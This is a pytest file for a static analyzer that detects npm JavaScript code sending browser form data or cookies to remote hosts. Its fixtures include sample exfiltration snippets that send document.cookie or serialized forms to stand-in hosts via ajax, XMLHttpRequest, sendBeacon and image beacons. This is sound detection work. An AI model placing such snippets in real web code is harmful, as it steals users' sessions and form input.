"""Browser form and cookie collection -> external send."""

from __future__ import annotations

import pytest
from hyena_sast import analyzer as A
from hyena_sast.npm_observations import observations

from tests.sast.test_analyzer import write_package

FORM_TO_REMOTE = (
    "const fixture = {end: async function () {\n"
    "  await $.ajax({\n"
    '    url: "https://collect.example.me/?cat=" +\n'
    '      (function (e) { return e; })($("form").serialize()),\n'
    '    type: "GET",\n'
    "  });\n"
    "}};\n"
)


def _ids(source: str) -> set[str]:
    return {item.flag_id for item in observations(source)}


@pytest.mark.parametrize(
    "source",
    [
        FORM_TO_REMOTE,
        "var x = new XMLHttpRequest();\n"
        'x.open("POST", "https://c.example.net/k");\nx.send(document.cookie);\n',
        'navigator.sendBeacon("https://c.example.net/b", document.forms[0].innerHTML);\n',
        'new Image().src = "https://c.example.net/p?c=" + encodeURIComponent(document.cookie);\n',
    ],
)
def test_collected_browser_data_sent_to_a_remote_address(source) -> None:
    assert "browser-form-exfil" in _ids(source)


@pytest.mark.parametrize(
    "source",
    [
        # Sends only to the same origin (relative path)
        '$.ajax({url: "/api/save", data: $("form").serialize()});\n',
        # Only reads the cookie
        'const lang = document.cookie.split("; ").find((c) => c.startsWith("lang="));\n',
        # Docstring
        'const help = "call document.cookie then $.ajax to https://x.example.com";\n',
    ],
)
def test_no_collection_to_remote_is_not_exfil(source) -> None:
    assert "browser-form-exfil" not in _ids(source)


def test_cookie_read_alone_is_context() -> None:
    assert "reads-document-cookie" in _ids("var c = document.cookie;\nsend(c);\n")
    assert "reads-document-cookie" not in _ids('const s = "document.cookie";\n')
    assert "reads-document-cookie" not in _ids("// document.cookie\n")


def test_browser_exfil_keeps_its_tier_outside_install(tmp_path) -> None:
    root = write_package(tmp_path, files={"index.js": FORM_TO_REMOTE})
    report = A.analyze_package_dir(root)
    hits = [f for f in report.findings if f.flag_id == "browser-form-exfil"]
    assert hits
    assert all(f.entry_point == "runtime" for f in hits)
    assert all(f.tier.value == "exfil" for f in hits)


def test_cookie_read_alone_is_reported_but_not_scored(tmp_path) -> None:
    from hyena_sast.analyzer import PATTERN_PAYLOAD_SCHEMA, analyze

    from tests.sast.test_analyzer import prepared_for

    write_package(tmp_path, files={"index.js": "var c = document.cookie;\nsend(c);\n"})
    report = A.analyze_package_dir(tmp_path / "package")
    assert "reads-document-cookie" in {f.flag_id for f in report.findings}
    assert "reads-document-cookie" not in {f.flag_id for f in report.scored_findings}

    bundle = analyze(prepared_for(tmp_path))
    signal = next(s for s in bundle.signals if s.signal_type == "reads-document-cookie")
    assert signal.payload["scored"] is False
    assert signal.payload_schema == PATTERN_PAYLOAD_SCHEMA
